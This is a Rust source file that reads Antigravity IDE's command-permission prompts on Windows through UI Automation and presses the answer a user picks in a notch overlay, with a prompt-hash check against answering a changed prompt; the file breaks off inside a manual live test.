//! Approving Antigravity's permission prompts from the notch (Windows).
//!
//! Antigravity is a VS Code fork with no hook, so its "Allow run <command>?" prompt (a chat-panel question with the answers
//! `1 Yes, allow this time`, `2 Yes, and always allow ... in this conversation`, ..., a write-in `No (tell the agent what to do
//! instead)`, and the buttons Skip / Submit) cannot be answered through the approval queue. The prompt is a page inside an Electron
//! window, so it is read and operated through UI Automation: Chromium builds its accessibility tree as soon as a UIA client asks, and
//! then the panel's radio rows and buttons are there by name, with Invoke / SelectionItem patterns. Checked on a running Antigravity
//! IDE: the tree of the chat panel (conversation title, `Message input`, `Send message`, every button) is readable and the buttons
//! carry `InvokePattern`. How a prompt itself looks is read off the IDE's bundled panel code (`resources/app/out/jetskiAgent/main.js`:
//! a `radiogroup` of `<input type=radio>` rows inside `<label>`s, then Skip and Submit), not off a live prompt.
//!
//! * [`Tracker`] (pure, tested): which waiting Antigravity sessions get a probe, the choices of the last probe, an answer under way.
//! * [`choices`] / [`plan`]: the notch's choices from the names of the rows, and what to press for one of them.
//! * Windows only (`win`): finding the IDE window of a workspace, reading the prompt, pressing the controls. A control is pressed
//!   through its UIA pattern first, which needs no focus and so never steals it; only a row that offers no pattern at all gets its
//!   number typed, and then the IDE is raised for that and the window that was in front is raised again afterwards.
//!
//! Everything fails soft: no window, no readable tree or no recognisable prompt leaves the single choice `Open Antigravity`, which
//! brings the IDE to the front like any jump. macOS is not covered (no UI Automation there): its notch always offers that choice.

use serde_json::{json, Value};
use std::collections::HashMap;

/// The agent id this module serves.
pub const AGENT: &str = "antigravity";
const APP: &str = "Antigravity";
/// The choice that only brings the IDE to the front.
pub const OPEN: &str = "open";
/// The choice that skips the prompt (Antigravity's Skip button).
const DENY: &str = "deny";
/// A waiting session is looked at this often, and an answered one is hidden this long.
const PROBE_EVERY_MS: i64 = 2_500;
const ANSWERED_HOLD_MS: i64 = 8_000;

// ----------------------------------------------------------------------------------------------------------------- choices

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    Allow,
    Always,
    Deny,
    Other,
}

impl Kind {
    fn as_str(self) -> &'static str {
        match self {
            Kind::Allow => "allow",
            Kind::Always => "always",
            Kind::Deny => "deny",
            Kind::Other => "other",
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Choice {
    pub id: String,
    pub label: String,
    pub kind: Kind,
}

impl Choice {
    fn new(id: &str, label: &str, kind: Kind) -> Choice {
        Choice { id: id.into(), label: label.into(), kind }
    }
    fn json(&self) -> Value {
        json!({ "id": self.id, "label": self.label, "kind": self.kind.as_str() })
    }
}

/// How long an answer lasts, as Antigravity words it.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Scope {
    Once,
    Conversation,
    Project,
    Workspace,
    Global,
}

impl Scope {
    fn id(self) -> &'static str {
        match self {
            Scope::Once => "allow",
            Scope::Conversation => "always-conversation",
            Scope::Project => "always-project",
            Scope::Workspace => "always-workspace",
            Scope::Global => "always",
        }
    }
    fn label(self) -> &'static str {
        match self {
            Scope::Once => "Allow once",
            Scope::Conversation => "Always (this conversation)",
            Scope::Project => "Always (this project)",
            Scope::Workspace => "Always (this workspace)",
            Scope::Global => "Always allow",
        }
    }
    fn kind(self) -> Kind {
        if self == Scope::Once {
            Kind::Allow
        } else {
            Kind::Always
        }
    }
}

/// An option row's name without the shortcut number the panel prints in front of it (`1 Yes, ...`, `2. Yes, ...`).
fn strip_marker(name: &str) -> &str {
    name.trim().trim_start_matches(|c: char| c.is_ascii_digit()).trim_start_matches(['.', ')', ':', '-', ' ', '\u{a0}', '\t'])
}

/// Which answer an option row stands for; `None` for the rows that are not an allowance (`No (tell the agent ...)`, a question's
/// answers).
fn scope_of(name: &str) -> Option<Scope> {
    let t = strip_marker(name).to_lowercase();
    if !(t.starts_with("yes") || t.starts_with("allow") || t.starts_with("always") || t.starts_with("save rule")) {
        return None;
    }
    if !(t.contains("always") || t.contains("save rule")) {
        return Some(Scope::Once);
    }
    Some(if t.contains("conversation") {
        Scope::Conversation
    } else if t.contains("workspace") {
        Scope::Workspace
    } else if t.contains("project") {
        Scope::Project
    } else {
        Scope::Global
    })
}

/// What the chat panel shows right now: the question, the names of its radio rows in order, and whether its buttons are there.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Prompt {
    pub text: String,
    pub options: Vec<String>,
    pub skip: bool,
    pub submit: bool,
}

impl Prompt {
    /// A permission prompt (not one of the agent's questions) that can be answered: some allowing row and a Submit button.
    pub fn is_permission(&self) -> bool {
        self.submit && self.options.iter().any(|o| scope_of(o).is_some())
    }

    /// What identifies the prompt: a SHA-256 over its question and its (sorted) rows. The island shows a prompt together with this id and
    /// sends it back with the answer; an answer is only pressed on a window that shows a prompt with the very same id, so a prompt that
    /// replaced the one the user looked at is never answered by that click.
    pub fn id(&self) -> String {
        use sha2::{Digest, Sha256};
        let mut rows: Vec<String> = self.options.iter().map(|o| tidy(o)).collect();
        rows.sort();
        let mut h = Sha256::new();
        h.update(b"vibeplay-ide-prompt\0");
        let mut part = |s: &str| {
            h.update((s.len() as u64).to_le_bytes());
            h.update(s.as_bytes());
        };
        part(&tidy(&self.text));
        for r in &rows {
            part(r);
        }
        h.finalize().iter().map(|b| format!("{:02x}", b)).collect()
    }
}

const CHANGED: &str = "The prompt in Antigravity changed since it was shown: check it and answer again";

/// The window to answer in: the first of `live` (windows with the prompt they show now) whose prompt is the one the user was shown.
/// `Err` when none is, naming whether a different prompt took its place.
fn same_prompt(live: &[(isize, Prompt)], shown: &Prompt) -> Result<isize, String> {
    let want = shown.id();
    if let Some((w, _)) = live.iter().filter(|(_, p)| p.is_permission()).find(|(_, p)| p.id() == want) {
        return Ok(*w);
    }
    Err(if live.iter().any(|(_, p)| p.is_permission()) { CHANGED } else { "Antigravity shows no permission prompt (any more)" }.into())
}

/// The choices the notch offers for `prompt`: every allowing row once (in the panel's order), then Deny (Skip). A prompt that is not
/// readable or not a permission prompt leaves only `Open Antigravity`.
pub fn choices(prompt: Option<&Prompt>) -> Vec<Choice> {
    let open = vec![Choice::new(OPEN, "Open Antigravity", Kind::Other)];
    let Some(p) = prompt.filter(|p| p.is_permission()) else { return open };
    let mut out: Vec<Choice> = Vec::new();
    for o in &p.options {
        if let Some(s) = scope_of(o) {
            if !out.iter().any(|c| c.id == s.id()) {
                out.push(Choice::new(s.id(), s.label(), s.kind()));
            }
        }
    }
    out.push(Choice::new(DENY, "Deny", Kind::Deny));
    out
}

/// One press on the panel.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Action {
    /// The option row at this index (0-based among the radio rows).
    Select(usize),
    Submit,
    Skip,
}

/// What to press for choice `id`, in order; `None` when the panel no longer has that choice.
pub fn plan(id: &str, prompt: &Prompt) -> Option<Vec<Action>> {
    if id == DENY {
        return prompt.is_permission().then(|| vec![Action::Skip]);
    }
    let at = prompt.options.iter().position(|o| scope_of(o).is_some_and(|s| s.id() == id))?;
    prompt.submit.then(|| vec![Action::Select(at), Action::Submit])
}

/// How a press reaches the panel.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Method {
    /// The control's own UI Automation pattern: works in the background.
    Pattern,
    /// Typing into the IDE, which has to be in front.
    Keys,
}

impl Method {
    pub fn steals_focus(self) -> bool {
        self == Method::Keys
    }
}

/// The methods in the order they are tried: whatever needs no focus comes first.
pub const METHODS: [Method; 2] = [Method::Pattern, Method::Keys];

/// What came of one attempt.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Attempt {
    /// Every press went through (whether the prompt went away is checked separately).
    Pressed,
    /// The control offers no pattern (or it failed before anything was pressed): nothing happened yet.
    Unavailable,
    /// The window shows another prompt than the one that was to be answered: nothing more was pressed.
    Changed,
}

/// Whether to go on to the next method. Only when nothing was pressed: typing after a press that went through would answer whatever
/// prompt follows it.
pub fn escalate(a: Attempt) -> bool {
    a == Attempt::Unavailable
}

/// A key to type.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Key {
    Digit(u8),
    Enter,
    Escape,
}

/// The keys that do what `plan` presses: the row's number, then Enter for Submit; Skip is Escape.
pub fn keys_for(actions: &[Action]) -> Vec<Key> {
    actions
        .iter()
        .filter_map(|a| match *a {
            Action::Select(i) => u8::try_from(i + 1).ok().filter(|n| *n <= 9).map(Key::Digit),
            Action::Submit => Some(Key::Enter),
            Action::Skip => Some(Key::Escape),
        })
        .collect()
}

// ---------------------------------------------------------------------------------------------------------------- reading text

/// A name or text of the panel with runs of white space (and the zero-width marks Chromium leaves) collapsed.
fn tidy(s: &str) -> String {
    s.split(|c: char| c.is_whitespace() || c == '\u{200b}' || c == '\u{feff}').filter(|w| !w.is_empty()).collect::<Vec<_>>().join(" ")
}

/// Texts that belong to the buttons and the shortcut hints, not to the question.
fn is_noise(t: &str) -> bool {
    let l = t.to_lowercase();
    t.chars().all(|c| c.is_ascii_digit() || !c.is_alphanumeric()) || matches!(l.as_str(), "skip" | "submit" | "continue" | "enter" | "esc" | "escape" | "ctrl" | "ctrl+enter")
}

/// The question of the prompt: the texts the panel shows before its first option row (the rows' own texts, the shortcut digits and
/// the button labels left out), the last few of them joined.
pub fn extract_prompt(texts: &[String], options: &[String]) -> String {
    let first = options.first().map(|o| strip_marker(o).to_lowercase()).filter(|f| !f.is_empty());
    let mut parts: Vec<String> = Vec::new();
    for t in texts {
        let t = tidy(t);
        if t.is_empty() || is_noise(&t) {
            continue;
        }
        if let Some(f) = first.as_deref() {
            if t.to_lowercase().contains(f) {
                break;
            }
        }
        if options.iter().any(|o| tidy(strip_marker(o)) == t) {
            break;
        }
        parts.push(t);
    }
    let from = parts.len().saturating_sub(6);
    parts[from..].join(" ").chars().take(200).collect()
}

// -------------------------------------------------------------------------------------------------------------- finding the window

/// A top-level IDE window.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Win {
    pub id: isize,
    pub title: String,
}

/// The last folder of a workspace path (`c:/Users/me/app/` -> `app`), lower case.
fn folder_of(cwd: &str) -> String {
    cwd.trim().trim_end_matches(['/', '\\']).rsplit(['/', '\\']).next().unwrap_or("").trim().to_lowercase()
}

/// The workspace names a window title carries: `main.rs - founderhub - Antigravity IDE` -> [`main.rs`, `founderhub`] (the last part is
/// the application; `founderhub (Workspace)` is the workspace `founderhub`).
fn title_parts(title: &str) -> Vec<String> {
    let parts: Vec<&str> = title.split(" - ").collect();
    let keep = parts.len().saturating_sub(1);
    parts[..keep]
        .iter()
        .map(|p| {
            let p = p.trim().to_lowercase();
            p.strip_suffix(" (workspace)").unwrap_or(&p).trim().to_string()
        })
        .collect()
}

/// The windows to look in for a session whose workspace is `cwd` (`wins` front to back): those whose title names the folder. When none
/// does (or the workspace is unknown) the only window there is is still the one; with several, nothing says which one belongs to the
/// session, and pressing a button in the wrong workspace is worse than offering none.
pub fn windows_for(wins: &[Win], cwd: &str) -> Vec<isize> {
    let folder = folder_of(cwd);
    if !folder.is_empty() {
        let hit: Vec<isize> = wins.iter().filter(|w| title_parts(&w.title).contains(&folder)).map(|w| w.id).collect();
        if !hit.is_empty() {
            return hit;
        }
    }
    if wins.len() == 1 {
        return vec![wins[0].id];
    }
    Vec::new()
}

// ------------------------------------------------------------------------------------------------------------------------ tracker

/// A waiting Antigravity session, as the session list says it.
#[derive(Clone, Copy, Debug)]
pub struct Waiting<'a> {
    pub id: &'a str,
    pub cwd: &'a str,
    /// What the watcher said the agent asks for (`Antigravity needs your permission: ...`).
    pub prompt: &'a str,
}

/// A look at a session's window to run.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Probe {
    pub id: String,
    pub cwd: String,
}

/// An answer to run: `prompt` is what the island showed and the user answered.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Approval {
    pub id: String,
    pub cwd: String,
    pub choice: String,
    pub prompt: Prompt,
}

struct Entry {
    cwd: String,
    said: String,
    seen: Option<Prompt>,
    next_probe: i64,
    probing: bool,
    busy: bool,
    error: Option<String>,
    answered_at: Option<i64>,
}

impl Entry {
    fn new(w: &Waiting) -> Entry {
        Entry { cwd: w.cwd.into(), said: w.prompt.into(), seen: None, next_probe: 0, probing: false, busy: false, error: None, answered_at: None }
    }
}

/// The approvals of the waiting Antigravity sessions of the island: what to look at, what the last look found, what is under way.
#[derive(Default)]
pub struct Tracker {
    entries: HashMap<String, Entry>,
}

impl Tracker {
    pub fn new() -> Tracker {
        Tracker::default()
    }

    /// The sessions waiting now. Returns the looks that are due. A session that stopped waiting is forgotten; one that asks something
    /// else starts over.
    pub fn sync(&mut self, now: i64, waiting: &[Waiting]) -> Vec<Probe> {
        self.entries.retain(|id, _| waiting.iter().any(|w| w.id == id));
        let mut due = Vec::new();
        for w in waiting {
            let e = self.entries.entry(w.id.to_string()).or_insert_with(|| Entry::new(w));
            if e.said != w.prompt || e.cwd != w.cwd {
                *e = Entry::new(w);
            }
            if e.answered_at.is_some_and(|t| now - t >= ANSWERED_HOLD_MS) {
                // still waiting long after the answer: another prompt (or the answer did not take)
                e.answered_at = None;
                e.seen = None;
                e.next_probe = 0;
            }
            if e.answered_at.is_none() && !e.busy && !e.probing && now >= e.next_probe {
                e.probing = true;
                due.push(Probe { id: w.id.into(), cwd: w.cwd.into() });
            }
        }
        due
    }

    /// What a look found (`None`: no prompt readable).
    pub fn on_probe(&mut self, id: &str, now: i64, found: Option<Prompt>) {
        if let Some(e) = self.entries.get_mut(id) {
            e.probing = false;
            e.next_probe = now + PROBE_EVERY_MS;
            e.seen = found.filter(Prompt::is_permission);
        }
    }

    /// The user picked `choice` of the prompt `prompt_id` (the `promptId` of the row they clicked). `Some` when an answer is to run now;
    /// `None` when there is nothing to answer (or one is running), or when the prompt the last look found is no longer the one the row
    /// showed (the row says so).
    pub fn begin(&mut self, id: &str, choice: &str, prompt_id: &str) -> Option<Approval> {
        let e = self.entries.get_mut(id)?;
        if e.busy || e.answered_at.is_some() || !choices(e.seen.as_ref()).iter().any(|c| c.id == choice) || choice == OPEN {
            return None;
        }
        let prompt = e.seen.clone()?;
        if prompt.id() != prompt_id {
            e.error = Some(CHANGED.into());
            return None;
        }
        e.busy = true;
        e.error = None;
        Some(Approval { id: id.into(), cwd: e.cwd.clone(), choice: choice.into(), prompt })
    }

    /// The answer ran.
    pub fn finish(&mut self, id: &str, now: i64, result: Result<(), String>) {
        if let Some(e) = self.entries.get_mut(id) {
            e.busy = false;
            e.next_probe = now;
            match result {
                Ok(()) => {
                    e.answered_at = Some(now);
                    e.seen = None;
                }
                Err(why) => e.error = Some(why),
            }
        }
    }

    /// The row data the island shows: `session id -> (external, externalError)`. A session whose prompt was just answered shows none.
    /// `external.promptId` identifies the prompt the choices belong to (absent while none was read); the answer carries it back.
    pub fn rows(&self) -> HashMap<String, (Value, Option<String>)> {
        self.entries
            .iter()
            .filter(|(_, e)| e.answered_at.is_none())
            .map(|(id, e)| {
                let text = e.seen.as_ref().map(|p| p.text.clone()).filter(|t| !t.is_empty()).unwrap_or_else(|| e.said.clone());
                let list: Vec<Value> = choices(e.seen.as_ref()).iter().map(Choice::json).collect();
                let mut ext = json!({ "app": APP, "prompt": text, "choices": list, "busy": e.busy });
                if let Some(p) = &e.seen {
                    ext["promptId"] = json!(p.id());
                }
                (id.clone(), (ext, e.error.clone()))
            })
            .collect()
    }
}

// ------------------------------------------------------------------------------------------------------------------ the IDE side

/// Looks at the prompt of the IDE window that has the workspace `cwd` open.
pub fn probe(cwd: &str) -> Option<Prompt> {
    imp::probe(cwd)
}

/// Answers `choice` (see [`choices`]) of the prompt `shown` (what the island showed and the user answered) in the IDE window of `cwd`;
/// `Ok` once the prompt is gone. The prompt the window shows now is read again and has to be identical to `shown` (question and rows),
/// else nothing is pressed.
pub fn approve(cwd: &str, choice: &str, shown: &Prompt) -> Result<(), String> {
    imp::approve(cwd, choice, shown)
}

#[cfg(not(windows))]
mod imp {
    use super::Prompt;
    pub fn probe(_cwd: &str) -> Option<Prompt> {
        None
    }
    pub fn approve(_cwd: &str, _choice: &str, _shown: &Prompt) -> Result<(), String> {
        Err("Approving inside Antigravity needs Windows".into())
    }
}

#[cfg(windows)]
mod imp {
    use super::*;
    use std::ffi::c_void;
    use std::time::{Duration, Instant};
    use windows::core::{Interface, BOOL, PWSTR};
    use windows::Win32::Foundation::{CloseHandle, HWND, LPARAM};
    use windows::Win32::System::Com::{CoCreateInstance, CoInitializeEx, CLSCTX_INPROC_SERVER, COINIT_MULTITHREADED};
    use windows::Win32::System::Threading::{
        AttachThreadInput, GetCurrentThreadId, OpenProcess, QueryFullProcessImageNameW, PROCESS_NAME_WIN32, PROCESS_QUERY_LIMITED_INFORMATION,
    };
    use windows::Win32::System::Variant::VARIANT;
    use windows::Win32::UI::Accessibility::{
        CUIAutomation, IUIAutomation, IUIAutomationCondition, IUIAutomationElement, IUIAutomationInvokePattern,
        IUIAutomationLegacyIAccessiblePattern, IUIAutomationSelectionItemPattern, TreeScope_Descendants, UIA_ButtonControlTypeId,
        UIA_ControlTypePropertyId, UIA_InvokePatternId, UIA_LegacyIAccessiblePatternId, UIA_RadioButtonControlTypeId,
        UIA_SelectionItemPatternId, UIA_TextControlTypeId,
    };
    use windows::Win32::UI::Input::KeyboardAndMouse::{
        SendInput, INPUT, INPUT_0, INPUT_KEYBOARD, KEYBDINPUT, KEYBD_EVENT_FLAGS, KEYEVENTF_KEYUP, VIRTUAL_KEY, VK_ESCAPE, VK_RETURN,
    };
    use windows::Win32::UI::WindowsAndMessaging::{
        BringWindowToTop, EnumWindows, GetForegroundWindow, GetWindowTextW, GetWindowThreadProcessId, IsIconic, IsWindow, IsWindowVisible,
        SetForegroundWindow, ShowWindow, SW_RESTORE,
    };

    thread_local! {
        /// COM is set up once per thread that talks to UI Automation (free threaded, like the tab tracker).
        static COM: () = unsafe {
            let _ = CoInitializeEx(None, COINIT_MULTITHREADED);
        };
    }

    fn hwnd(id: isize) -> HWND {
        HWND(id as *mut c_void)
    }

    fn stem_of(pid: u32) -> Option<String> {
        // SAFETY: plain process query; the handle is closed again
        unsafe {
            let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid).ok()?;
            let mut buf = [0u16; 1024];
            let mut len = buf.len() as u32;
            let r = QueryFullProcessImageNameW(h, PROCESS_NAME_WIN32, PWSTR(buf.as_mut_ptr()), &mut len);
            let _ = CloseHandle(h);
            r.ok()?;
            let path = String::from_utf16_lossy(&buf[..len as usize]);
            let file = path.rsplit(['\\', '/']).next()?;
            Some(file.strip_suffix(".exe").or_else(|| file.strip_suffix(".EXE")).unwrap_or(file).to_lowercase())
        }
    }

    /// The visible (or minimised) titled top-level windows with their process ids, front to back.
    fn all_windows() -> Vec<(Win, u32)> {
        unsafe extern "system" fn each(h: HWND, lparam: LPARAM) -> BOOL {
            // SAFETY: `lparam` is the `&mut Vec` passed to `EnumWindows` below, alive for the whole call
            let out = unsafe { &mut *(lparam.0 as *mut Vec<(Win, u32)>) };
            // SAFETY: plain window queries on the handle EnumWindows just gave
            unsafe {
                if IsWindowVisible(h).as_bool() || IsIconic(h).as_bool() {
                    let mut buf = [0u16; 512];
                    let n = GetWindowTextW(h, &mut buf);
                    if n > 0 {
                        let mut pid = 0u32;
                        GetWindowThreadProcessId(h, Some(&mut pid));
                        out.push((Win { id: h.0 as isize, title: String::from_utf16_lossy(&buf[..n as usize]) }, pid));
                    }
                }
            }
            BOOL(1)
        }
        let mut out: Vec<(Win, u32)> = Vec::new();
        // SAFETY: the callback only touches `out`, which outlives the call
        unsafe {
            let _ = EnumWindows(Some(each), LPARAM(&mut out as *mut Vec<(Win, u32)> as isize));
        }
        out
    }

    /// Antigravity's top-level windows, front to back.
    fn ide_windows() -> Vec<Win> {
        all_windows().into_iter().filter(|(w, pid)| w.title.to_lowercase().contains("antigravity") && matches!(stem_of(*pid).as_deref(), Some("antigravity ide" | "antigravity"))).map(|(w, _)| w).collect()
    }

    /// One look at a window: the prompt's data and the elements to press.
    struct Panel {
        prompt: Prompt,
        options: Vec<IUIAutomationElement>,
        skip: Option<IUIAutomationElement>,
        submit: Option<IUIAutomationElement>,
    }

    struct Ui {
        auto: IUIAutomation,
        radio: IUIAutomationCondition,
        button: IUIAutomationCondition,
        text: IUIAutomationCondition,
    }

    fn name_of(e: &IUIAutomationElement) -> String {
        // SAFETY: a COM call on a live element; a failure (the element went away) is an empty name
        unsafe { e.CurrentName().map(|b| b.to_string()).unwrap_or_default() }
    }

    fn names_of(auto: &IUIAutomationElement, cond: &IUIAutomationCondition) -> Vec<IUIAutomationElement> {
        // SAFETY: COM calls on live elements; an error is an empty list
        unsafe {
            let Ok(arr) = auto.FindAll(TreeScope_Descendants, cond) else { return Vec::new() };
            let n = arr.Length().unwrap_or(0);
            (0..n).filter_map(|i| arr.GetElement(i).ok()).collect()
        }
    }

    impl Ui {
        fn new() -> Option<Ui> {
            COM.with(|_| {});
            // SAFETY: standard UI Automation setup
            unsafe {
                let auto: IUIAutomation = CoCreateInstance(&CUIAutomation, None, CLSCTX_INPROC_SERVER).ok()?;
                let cond = |t: i32| auto.CreatePropertyCondition(UIA_ControlTypePropertyId, &VARIANT::from(t)).ok();
                let radio = cond(UIA_RadioButtonControlTypeId.0)?;
                let button = cond(UIA_ButtonControlTypeId.0)?;
                let text = cond(UIA_TextControlTypeId.0)?;
                Some(Ui { auto, radio, button, text })
            }
        }

        /// The permission prompt of a window (`None`: the tree is not there or no prompt is on screen). The prompt's container is the
        /// nearest ancestor of the first radio row that also holds the Skip and Submit buttons.
        fn read(&self, window: isize) -> Option<Panel> {
            // SAFETY: COM calls on elements of a window that may vanish at any moment: every failure is a `None`
            unsafe {
                let root = self.auto.ElementFromHandle(hwnd(window)).ok()?;
                let arr = root.FindAll(TreeScope_Descendants, &self.radio).ok()?;
                if arr.Length().ok()? == 0 {
                    return None;
                }
                let walker = self.auto.ControlViewWalker().ok()?;
                let mut up = arr.GetElement(0).ok()?;
                for _ in 0..8 {
                    up = walker.GetParentElement(&up).ok()?;
                    let buttons = names_of(&up, &self.button);
                    let find = |hit: &dyn Fn(&str) -> bool| buttons.iter().find(|b| hit(&tidy(&name_of(b)).to_lowercase())).cloned();
                    let skip = find(&|n| n == "skip" || n.starts_with("skip "));
                    let submit = find(&|n| n == "submit" || n.starts_with("submit ") || n == "continue" || n.starts_with("continue "));
                    if skip.is_none() && submit.is_none() {
                        continue;
                    }
                    let options = names_of(&up, &self.radio);
                    let option_names: Vec<String> = options.iter().map(|o| tidy(&name_of(o))).collect();
                    let texts: Vec<String> = names_of(&up, &self.text).iter().map(name_of).collect();
                    let prompt = Prompt { text: extract_prompt(&texts, &option_names), options: option_names, skip: skip.is_some(), submit: submit.is_some() };
                    return Some(Panel { prompt, options, skip, submit });
                }
                None
            }
        }
    }

    /// Presses a control through the first pattern it has. `select` prefers SelectionItem (a radio row).
    fn press(e: &IUIAutomationElement, select: bool) -> bool {
        // SAFETY: COM pattern calls on a live element
        unsafe {
            let sel = || {
                e.GetCurrentPattern(UIA_SelectionItemPatternId).ok().and_then(|p| p.cast::<IUIAutomationSelectionItemPattern>().ok()).is_some_and(|p| p.Select().is_ok())
            };
            let inv = || e.GetCurrentPattern(UIA_InvokePatternId).ok().and_then(|p| p.cast::<IUIAutomationInvokePattern>().ok()).is_some_and(|p| p.Invoke().is_ok());
            let legacy = || {
                e.GetCurrentPattern(UIA_LegacyIAccessiblePatternId).ok().and_then(|p| p.cast::<IUIAutomationLegacyIAccessiblePattern>().ok()).is_some_and(|p| p.DoDefaultAction().is_ok())
            };
            if select {
                sel() || inv() || legacy()
            } else {
                inv() || legacy() || sel()
            }
        }
    }

    fn sleep(ms: u64) {
        std::thread::sleep(Duration::from_millis(ms));
    }

    /// `true` once the prompt `before` is no longer on the window (gone, or another question), looked at for a few seconds.
    fn gone(ui: &Ui, window: isize, before: &Prompt) -> bool {
        let until = Instant::now() + Duration::from_millis(4_000);
        loop {
            let now = ui.read(window).map(|p| p.prompt);
            if now.as_ref().is_none_or(|p| p.text != before.text || p.options != before.options) {
                return true;
            }
            if Instant::now() >= until {
                return false;
            }
            sleep(250);
        }
    }

    /// The presses of `actions` through UI Automation. The panel redraws after a pick, so Submit is looked up again after it, and each
    /// press is only made while the window still shows the prompt with id `want`.
    fn by_pattern(ui: &Ui, window: isize, actions: &[Action], want: &str) -> Attempt {
        for (n, a) in actions.iter().enumerate() {
            if n > 0 {
                sleep(300);
            }
            let Some(panel) = ui.read(window) else { return if n == 0 { Attempt::Unavailable } else { Attempt::Pressed } };
            if panel.prompt.id() != want {
                return Attempt::Changed;
            }
            let target = match *a {
                Action::Select(i) => panel.options.get(i).map(|e| (e, true)),
                Action::Submit => panel.submit.as_ref().map(|e| (e, false)),
                Action::Skip => panel.skip.as_ref().map(|e| (e, false)),
            };
            let pressed = target.is_some_and(|(e, select)| press(e, select));
            if !pressed {
                return if n == 0 { Attempt::Unavailable } else { Attempt::Pressed };
            }
        }
        Attempt::Pressed
    }

    fn raise(window: isize) {
        // SAFETY: window-manager calls on a handle that was just checked; the input attach is undone before returning
        unsafe {
            let h = hwnd(window);
            if !IsWindow(Some(h)).as_bool() {
                return;
            }
            if IsIconic(h).as_bool() {
                let _ = ShowWindow(h, SW_RESTORE);
            }
            let this = GetCurrentThreadId();
            let front = GetForegroundWindow();
            let front_thread = if front.0.is_null() { 0 } else { GetWindowThreadProcessId(front, None) };
            let attached = front_thread != 0 && front_thread != this && AttachThreadInput(this, front_thread, true).as_bool();
            let _ = BringWindowToTop(h);
            let _ = SetForegroundWindow(h);
            if attached {
                let _ = AttachThreadInput(this, front_thread, false);
            }
        }
    }

    fn type_key(k: Key) -> bool {
        let vk = match k {
            Key::Digit(n) => VIRTUAL_KEY(0x30 + n as u16),
            Key::Enter => VK_RETURN,
            Key::Escape => VK_ESCAPE,
        };
        let ev = |flags: KEYBD_EVENT_FLAGS| INPUT { r#type: INPUT_KEYBOARD, Anonymous: INPUT_0 { ki: KEYBDINPUT { wVk: vk, wScan: 0, dwFlags: flags, time: 0, dwExtraInfo: 0 } } };
        let events = [ev(KEYBD_EVENT_FLAGS(0)), ev(KEYEVENTF_KEYUP)];
        // SAFETY: two fully initialised INPUT structures and the size of one of them
        unsafe { SendInput(&events, std::mem::size_of::<INPUT>() as i32) as usize == events.len() }
    }

    /// Types `keys` into the IDE window: it is raised for that, and the window that was in front is raised again afterwards. `same` is
    /// asked before every key; once it says the prompt is another one, nothing more is typed.
    fn by_keys(window: isize, keys: &[Key], same: &dyn Fn() -> bool) -> Attempt {
        // SAFETY: reading the foreground window is a plain query
        let previous = unsafe { GetForegroundWindow() }.0 as isize;
        raise(window);
        let until = Instant::now() + Duration::from_millis(800);
        // SAFETY: as above
        while unsafe { GetForegroundWindow() }.0 as isize != window && Instant::now() < until {
            sleep(40);
        }
        let mut ok = unsafe { GetForegroundWindow() }.0 as isize == window;
        let mut changed = false;
        if ok {
            sleep(150);
            for (n, k) in keys.iter().enumerate() {
                if n > 0 {
                    sleep(350);
                }
                if !same() {
                    changed = true;
                    break;
                }
                ok &= type_key(*k);
            }
        }
        if previous != 0 && previous != window {
            raise(previous);
        }
        if changed {
            Attempt::Changed
        } else if ok {
            Attempt::Pressed
        } else {
            Attempt::Unavailable
        }
    }

    pub fn probe(cwd: &str) -> Option<Prompt> {
        let ui = Ui::new()?;
        let wins = ide_windows();
        windows_for(&wins, cwd).into_iter().find_map(|w| ui.read(w).map(|p| p.prompt))
    }

    pub fn approve(cwd: &str, choice: &str, shown: &Prompt) -> Result<(), String> {
        let ui = Ui::new().ok_or("UI Automation is not available")?;
        let wins = ide_windows();
        let candidates = windows_for(&wins, cwd);
        if candidates.is_empty() {
            return Err("No Antigravity window found".into());
        }
        let live: Vec<(isize, Prompt)> = candidates.into_iter().filter_map(|w| ui.read(w).map(|p| (w, p.prompt))).collect();
        let window = same_prompt(&live, shown)?;
        run(&ui, window, shown, choice)
    }

    /// Answers `prompt` (what `window` shows) with `choice`, and checks that the prompt went away.
    fn run(ui: &Ui, window: isize, prompt: &Prompt, choice: &str) -> Result<(), String> {
        let actions = plan(choice, prompt).ok_or("Antigravity does not offer that answer (any more)")?;
        let want = prompt.id();
        let mut pressed = false;
        for method in METHODS {
            if method.steals_focus() {
                crate::wp_info!("Antigravity approval: the buttons offer no pattern, typing into the IDE");
            }
            let attempt = match method {
                Method::Pattern => by_pattern(ui, window, &actions, &want),
                Method::Keys => by_keys(window, &keys_for(&actions), &|| ui.read(window).is_some_and(|p| p.prompt.id() == want)),
            };
            if attempt == Attempt::Changed {
                return Err(CHANGED.into());
            }
            if !escalate(attempt) {
                pressed = true;
                break;
            }
        }
        if !pressed {
            return Err("Could not press the buttons in Antigravity".into());
        }
        if gone(ui, window, prompt) {
            Ok(())
        } else {
            Err("Antigravity still shows the prompt".into())
        }
    }

    /// Checks against real windows, run by hand (`cargo test -p waitplay-app --bin waitplay live_ -- --ignored --nocapture`).
    #[cfg(test)]
    mod live {
        use super::*;
        use windows::Win32::UI::Accessibility::UIA_ComboBoxControlTypeId;

        fn window_with(title: &str) -> Option<isize> {
            all_windows().into_iter().find(|(w, _)| w.title.contains(title)).map(|(w, _)| w.id)
        }

        /// The chat panel of the running Antigravity IDE is readable; the message box is found and focused (nothing is sent).
        #[test]
        #[ignore]
        fn live_the_ide_chat_panel_is_readable() {
            let ui = Ui::new().expect("UI Automation");
            let wins = ide_windows();
            println!("IDE windows: {wins:?}");
            let w = wins.first().expect("no Antigravity window").id;
            println!("permission prompt on screen: {:?}", ui.read(w).map(|p| p.prompt));
            // SAFETY: COM calls on the live window
            unsafe {
                let root = ui.auto.ElementFromHandle(hwnd(w)).unwrap();
                let buttons = names_of(&root, &ui.button);
